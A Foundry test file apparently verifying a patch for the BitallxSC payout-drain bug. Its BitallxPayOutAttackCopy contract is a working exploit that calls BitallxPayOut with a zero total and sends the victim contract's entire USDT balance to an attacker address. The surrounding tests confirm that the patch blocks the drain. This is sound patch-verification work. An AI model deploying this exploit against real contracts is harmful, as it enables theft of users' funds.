// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BitallxSC (May 2025) payout drain.
//
// The fix (patch/fix.diff): BitallxPayOut() sums amount[] and requires the sum to equal
// totalSendAmount before any token moves, and requires the transferFrom that pulls
// totalSendAmount from the caller to succeed. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/BitallxSC.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-05-bitallx_exp -vv

address constant BITALLX_SC = 0xa5f3728767F834C591eE99C8C5854b752F39C385;
address constant USDT_TOKEN = 0x55d398326f99059fF775485246999027B3197955;

interface IBitallxPayOut {
    function BitallxPayOut(
        address tokencontract,
        address[] calldata wallet,
        uint256[] calldata amount,
        uint256 totalSendAmount
    ) external;
}

interface IUSDT {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

/// The attack from test/bitallx_exp.sol (BitallxPayOutAttack), unchanged: it runs in the
/// constructor, pays the victim's whole USDT balance to itself and forwards it.
contract BitallxPayOutAttackCopy {
    constructor(address profitReceiver) {
        IUSDT usdt = IUSDT(USDT_TOKEN);
        uint256 victimBalance = usdt.balanceOf(BITALLX_SC);

        address[] memory wallets = new address[](1);
        wallets[0] = address(this);

        uint256[] memory amounts = new uint256[](1);
        amounts[0] = victimBalance;

        IBitallxPayOut(BITALLX_SC).BitallxPayOut(USDT_TOKEN, wallets, amounts, 0);

        require(usdt.transfer(profitReceiver, usdt.balanceOf(address(this))), "profit transfer failed");
    }
}

contract BitallxPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa5f3728767f834c591ee99c8c5854b752f39c385.hex";
    uint256 constant TREASURY = 2_029_473_999_999_999_986_000;
    // The fork state already has code at this test contract's first CREATE address
    // (test/bitallx_exp.sol fails with CreateCollision there), so the attack is deployed
    // with CREATE2 and a fixed salt.
    bytes32 constant SALT = bytes32(uint256(0xb17a11));

    IUSDT constant usdt = IUSDT(USDT_TOKEN);
    address private profitReceiver;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 49_758_338);
        profitReceiver = makeAddr("profitReceiver");
        vm.label(BITALLX_SC, "BitallxSC");
        vm.label(USDT_TOKEN, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(BITALLX_SC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack takes the whole treasury.
    function test_vulnerable_exploitDrainsTreasury() public {
        assertEq(usdt.balanceOf(BITALLX_SC), TREASURY);
        new BitallxPayOutAttackCopy{salt: SALT}(profitReceiver);
        emit log_named_decimal_uint("vulnerable: attacker USDT", usdt.balanceOf(profitReceiver), 18);
        emit log_named_decimal_uint("vulnerable: BitallxSC USDT", usdt.balanceOf(BITALLX_SC), 18);
        assertEq(usdt.balanceOf(profitReceiver), TREASURY, "attacker gets the treasury");
        assertEq(usdt.balanceOf(BITALLX_SC), 0, "treasury drained");
    }

    /// Patched: the same attack reverts and the treasury stays where it is.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(usdt.balanceOf(BITALLX_SC), TREASURY);
        vm.expectRevert(bytes("Payout must equal totalSendAmount"));
        new BitallxPayOutAttackCopy{salt: SALT}(profitReceiver);
        emit log_named_decimal_uint("patched: attacker USDT", usdt.balanceOf(profitReceiver), 18);
        emit log_named_decimal_uint("patched: BitallxSC USDT", usdt.balanceOf(BITALLX_SC), 18);
        assertEq(usdt.balanceOf(profitReceiver), 0, "attacker gets nothing");
        assertEq(usdt.balanceOf(BITALLX_SC), TREASURY, "treasury intact");
    }

    /// Patched: an honest batch payout still works and is funded only by the caller.
    function test_patched_batchPayoutStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        deal(USDT_TOKEN, alice, 500 ether);

        address[] memory wallets = new address[](2);
        wallets[0] = bob;
        wallets[1] = carol;
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 100 ether;
        amounts[1] = 200 ether;

        vm.startPrank(alice);
        usdt.approve(BITALLX_SC, 300 ether);
        IBitallxPayOut(BITALLX_SC).BitallxPayOut(USDT_TOKEN, wallets, amounts, 300 ether);
        vm.stopPrank();

        assertEq(usdt.balanceOf(bob), 100 ether, "bob paid");
        assertEq(usdt.balanceOf(carol), 200 ether, "carol paid");
        assertEq(usdt.balanceOf(alice), 200 ether, "alice paid exactly the total");
        assertEq(usdt.balanceOf(BITALLX_SC), TREASURY, "treasury untouched");

        // Paying out more than the deposit (or less) is rejected.
        amounts[1] = 250 ether;
        vm.startPrank(alice);
        usdt.approve(BITALLX_SC, 300 ether);
        vm.expectRevert(bytes("Payout must equal totalSendAmount"));
        IBitallxPayOut(BITALLX_SC).BitallxPayOut(USDT_TOKEN, wallets, amounts, 300 ether);
        vm.stopPrank();
        assertEq(usdt.balanceOf(BITALLX_SC), TREASURY, "treasury still untouched");
    }
}
